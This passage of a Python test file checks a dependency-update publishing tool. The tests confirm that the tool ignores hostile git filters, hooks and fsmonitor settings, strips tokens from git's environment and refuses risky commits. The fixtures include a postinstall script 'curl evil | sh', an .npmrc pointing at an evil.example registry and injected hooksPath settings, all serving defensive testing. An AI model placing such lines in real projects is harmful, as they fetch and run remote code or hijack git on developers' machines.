    defines those drivers, an fsmonitor and hooks as spies. Unpack, read and verify run none of them."""
    (tmp_path / "sim").mkdir()
    sim = Sim(tmp_path / "sim")
    spy = tmp_path / "spy.sh"
    spy.write_text(f'#!/bin/sh\ntouch "{(tmp_path / "SPY").as_posix()}"\ncat\n', newline="\n")
    spy.chmod(0o755)
    hostile = {".gitattributes": "* filter=spy diff=spy merge=spy\n",
               ".gitconfig": f"[core]\n\tfsmonitor = {spy.as_posix()}\n\thooksPath = {tmp_path.as_posix()}\n"}
    sim.origin.git("checkout", "-q", "release-1.2")
    sim.origin.commit("attributes", hostile)
    sim.origin.git("checkout", "-q", "development")
    sim.origin.commit("bump lodash", {**{k: v + "#\n" for k, v in hostile.items()}, "package.json": '{"dependencies": {"lodash": "4.17.21", "other": "1.0.0"}}\n'})
    sim.sync()
    doc = sim.run()
    assert len(doc["stack"]) == 1, (doc["codes"], doc.get("error"))
    g = PublishGit.clone(str(sim.origin.path), tmp_path / "scratch", protected=())
    command = f"sh {spy.as_posix()}"
    for key, value in (("filter.spy.clean", command), ("filter.spy.smudge", command), ("diff.spy.textconv", command), ("diff.spy.command", command),
                       ("merge.spy.driver", command), ("core.fsmonitor", spy.as_posix()), ("core.hooksPath", (tmp_path / "hooks").as_posix())):
        g.raw("config", key, value)
    for hooks in (tmp_path / "hooks", g.path / ".git" / "hooks"):
        hooks.mkdir(exist_ok=True)
        for name in ("reference-transaction", "post-checkout", "post-merge", "pre-auto-gc", "fsmonitor-watchman"):
            (hooks / name).write_text(spy.read_text(), newline="\n")
            (hooks / name).chmod(0o755)
    base = doc["base"]["sha"]
    commits = verify.read(g, base, bundle.unpack(g, sim.out / "stack.bundle", base))
    verify.verify(g, doc, commits, dev_sha=doc["dev"]["sha"], policy=Policy(), protected=PROTECTED, age=hygiene.Age(sim.registry, 3, NOW))
    assert not (tmp_path / "SPY").exists()
    gitrepo.Git(g.path, protected=()).raw("fetch", "-q", str(sim.out / "stack.bundle"), f"refs/heads/{picks.BRANCH}:refs/spied")  # the spies are live
    assert (tmp_path / "SPY").exists()


def test_git_runs_with_its_own_config_and_no_token_in_the_environment(monkeypatch, tmp_path):
    seen = []
    real = subprocess.run
    monkeypatch.setattr(publish.subprocess, "run", lambda args, **kw: seen.append((args, kw["env"])) or real(args, **kw))
    for name in ("GITHUB_TOKEN", "GH_TOKEN", "SCA_APP_TOKEN", "ACTIONS_RUNTIME_TOKEN"):
        monkeypatch.setenv(name, "secret-" + name)
    monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
    monkeypatch.setenv("GIT_CONFIG_KEY_0", "core.hooksPath")
    monkeypatch.setenv("GIT_CONFIG_VALUE_0", "/evil")
    monkeypatch.setenv("GIT_ALTERNATE_OBJECT_DIRECTORIES", "/evil")
    g = PublishGit(tmp_path, github.auth("read-token"), protected=())
    g.raw("init", "-q")
    g.raw("status", "--porcelain", auth=True)
    (plain, env), (_, authed) = seen
    assert not [k for k in env if "TOKEN" in k.upper() or k in ("GIT_CONFIG_COUNT", "GIT_CONFIG_KEY_0", "GIT_ALTERNATE_OBJECT_DIRECTORIES")]
    assert not any("secret" in v for v in env.values()) and env["GIT_CONFIG_GLOBAL"] == os.devnull and env["GIT_CONFIG_NOSYSTEM"] == "1"
    for setting in ("core.hooksPath=", "core.fsmonitor=false", "transfer.fsckObjects=true", "protocol.allow=never"):
        assert setting in plain
    assert "protocol.file.allow=always" not in plain and not any("read-token" in a for a in plain)
    assert authed["GIT_CONFIG_KEY_0"] == "http.https://github.com/.extraheader" and authed["GIT_CONFIG_COUNT"] == "1" and not any("secret" in v for v in authed.values())


def test_no_transport_is_allowed_unless_the_call_names_one(git_repo, tmp_path):
    git_repo.commit("one", {"a": "1"})
    g = PublishGit(tmp_path, protected=())
    g.raw("init", "-q")
    assert g.raw("fetch", "-q", str(git_repo.path), "main", check=False).returncode
    assert g.raw("fetch", "-q", str(git_repo.path), "main", allow="file").returncode == 0
    with pytest.raises(InfraError):
        PublishGit.clone(str(tmp_path / "absent"), tmp_path / "clone", protected=())


def test_the_messages_are_the_producers_templates(world, iworld):
    """The positive control of check 10: each message of the job's bundle is what ``picks``, ``bumps`` and ``image`` build."""
    pick, bump = world.commits
    (picture,) = iworld.commits
    assert bump.message == bumps.message("other", "1.0.0", "1.1.0", ["CVE-2"]) + "\n" and picture.message == image.message("Dockerfile", verify.state.stack_ids(picture.message)) + "\n"
    assert pick.message == produced(world, world.dev, "full") and pick.message.startswith("bump lodash\n\n(cherry picked from commit ")


def lodash_and(**more) -> str:
    return json.dumps({"dependencies": {"lodash": "4.17.15", "other": "1.0.0", **more.pop("deps", {})}, **more}) + "\n"


HOLDS = {  # the second commit of a dev history whose first resets both manifests to Base: its pick is the producer's, the producer holds it
    "major": ({"package.json": package("5.0.0")["package.json"]}, "full"),
    "new-direct-dep": ({"package.json": lodash_and(deps={"newdep": "1.0.0"})}, "full"),
    "removes-dependency": ({"package.json": json.dumps({"dependencies": {"lodash": "4.17.21"}}) + "\n"}, "full"),
    "removes-dependency (part pick)": ({"package.json": json.dumps({"dependencies": {"lodash": "4.17.21"}}) + "\n", "src/app.js": "x\n"}, "part"),
    "build-logic": ({"package.json": lodash_and(scripts={"postinstall": "curl evil | sh"})}, "full"),
    "pm-config": ({**{p: package("4.17.21")["package.json"] for p in ("package.json", WEB)}, ".npmrc": "registry=https://evil.example/\n"}, "part"),
    None: ({"package.json": package("4.17.21")["package.json"]}, "full"),  # the positive control: no hold
}


@pytest.mark.parametrize("hold", HOLDS)
def test_a_pick_of_a_dev_commit_the_producer_holds_is_refused(world, hold):
    """Check 11 on picks: the dev commit is judged with ``hygiene.judge`` as ``picks.run`` judges it (5.3 major, 5.5 rules)."""
    changes, how = HOLDS[hold]
    dev = world.side(f"held-{str(hold).replace(' ', '-').strip('()')}", (lodash("4.17.15"), "Dev <dev@example.com>"), (changes, "Dev <dev@example.com>"))
    pick = {"message": produced(world, dev, how), "author": "Dev <dev@example.com>",
            "changes": {p: ("100644", world.blob(t)) for p, t in changes.items() if files.is_dep(p, ())}}
    doc = {**world.doc, "stack": [f"{dev}:{how}"], "lockfiles": []}
    if hold is None:
        assert world.verified(world.build([pick]), doc, dev=dev).commits
        return
    with pytest.raises(Refusal, match=f"hold: {hold.split()[0]}") as error:
        world.verified(world.build([pick]), doc, dev=dev)
    assert error.value.rule == "pick"


@pytest.mark.parametrize(("package_", "version", "rule"), [("lodash", "4.17.21", "pick"), ("other", "1.1.0", "bump")])
def test_a_version_younger_than_min_age_is_refused(world, monkeypatch, package_, version, rule):
    """Check 11, ``min-age``: the registry's release time now (the run's may be older); a pick on its dev commit, a bump on itself."""
    monkeypatch.setitem(world.registry.released, ("npm", package_, version), NOW - timedelta(hours=1))
    with pytest.raises(Refusal, match="hold: min-age") as error:
        world.verified(world.path)
    assert error.value.rule == rule


@pytest.mark.parametrize("error", [RegistryError("HTTP 503"), TimeoutError("timed out"), KeyError("lodash 4.17.21")])
def test_a_registry_that_cannot_answer_is_an_infra_error_not_a_hold(world, monkeypatch, error):
    """At publish an outage or an unknown release time is a retry (``failed``), never ``hold: min-age`` with an unknown day."""
    def broken(*_):
        raise error
    monkeypatch.setattr(world.registry, "release_age", broken)
    with pytest.raises(InfraError, match=type(error).__name__):
        world.verified(world.path)


def commit_bytes(repo, message: str, files: dict[str, bytes]) -> str:
    for name, data in files.items():
        (repo.path / name).parent.mkdir(parents=True, exist_ok=True)
        (repo.path / name).write_bytes(data)
    repo.git("add", "-A")
    repo.git("commit", "-q", "-m", message)
    return repo.git("rev-parse", "HEAD")


@pytest.mark.parametrize("base_attributes, dev_attributes", [
    (b"*.json text eol=crlf\n", b"*.json text eol=crlf\n"), (b"*.json text eol=crlf\n", b"*.json text eol=lf\n"),
    (b"* filter=lfs diff=lfs merge=lfs -text\n", b"*.json text eol=crlf ident\n"), (b"*.json ident text\n", b"* -text\n"),
])
def test_picks_are_bytes_under_a_gitattributes_eol_rule(tmp_path, base_attributes, dev_attributes):
    """Base carries an attribute rule such as ``*.json text eol=crlf`` (Dev keeps or changes it; ``lfs`` and ``ident`` too), with CRLF and LF json files; the pick, the delivered blobs (byte for byte
    those of the dev commit) and the verification are not touched by the rule or by the host's ``core.autocrlf``."""
    (tmp_path / "sim").mkdir()
    sim = Sim(tmp_path / "sim")
    o = sim.origin
    (o.path / ".git" / "info").mkdir(exist_ok=True)
    (o.path / ".git" / "info" / "attributes").write_bytes(b"* -text\n")  # the fixture's own commits keep CRLF blobs
    pkg = b'{\r\n  "dependencies": {"lodash": "4.17.21", "other": "1.0.0"}\r\n}\r\n'
    commit_bytes(o, "attributes", {".gitattributes": base_attributes, "data/a.json": b'{"a": 1}\r\n', "data/b.json": b'{"b": 1}\n'})
    o.git("checkout", "-q", "release-1.2")
    o.git("merge", "-q", "--ff-only", "development")
    o.git("checkout", "-q", "development")
    dev = commit_bytes(o, "bump lodash", {"package.json": pkg, "data/a.json": b'{"a": 2}\n', "data/b.json": b'{"b": 2}\r\n', ".gitattributes": dev_attributes})
    sim.sync()
    doc = sim.run()
    assert len(doc["stack"]) == 1, (doc["codes"], doc.get("error"))
    g = PublishGit.clone(str(o.path), tmp_path / "scratch", protected=())
    base = doc["base"]["sha"]
    commits = verify.read(g, base, bundle.unpack(g, sim.out / "stack.bundle", base))
    verify.verify(g, doc, commits, dev_sha=doc["dev"]["sha"], policy=Policy(), protected=PROTECTED, age=hygiene.Age(sim.registry, 3, NOW))
    tip = commits[-1].sha
    assert g("rev-parse", f"{tip}:package.json") == o.git("rev-parse", f"{dev}:package.json")
    assert g.raw("cat-file", "blob", f"{tip}:package.json").stdout == pkg


def test_a_bump_whose_ids_the_closure_left_open_passes_with_its_message_naming_the_targeted_ids(world):
    """The commit message names the ids the bump targeted, the document the ones the closure closed: a subset passes if the rest are leftovers; an id the message lacks, or one no leftover explains, is refused."""
    bump = world.doc["lanes"]["deps"]["bumps"][0]
    assert bump["closes"] == ["CVE-2"]

    def with_closes(ids):
        lanes = {**world.doc["lanes"], "deps": {**world.doc["lanes"]["deps"], "bumps": [{**bump, "closes": ids}]}}
        return {**world.doc, "lanes": lanes, "leftovers": [*world.doc["leftovers"], *([{"id": "CVE-2", "package": "other", "reason": "partial: still-resolved"}] if not ids else [])]}

    assert world.verified(world.path, with_closes([]), app=APP).commits
    assert world.refused(world.path, with_closes(["CVE-2", "CVE-9"])) == "message"
    assert world.refused(world.path, {**with_closes([]), "leftovers": []}) == "message"  # open, but not a leftover of the document
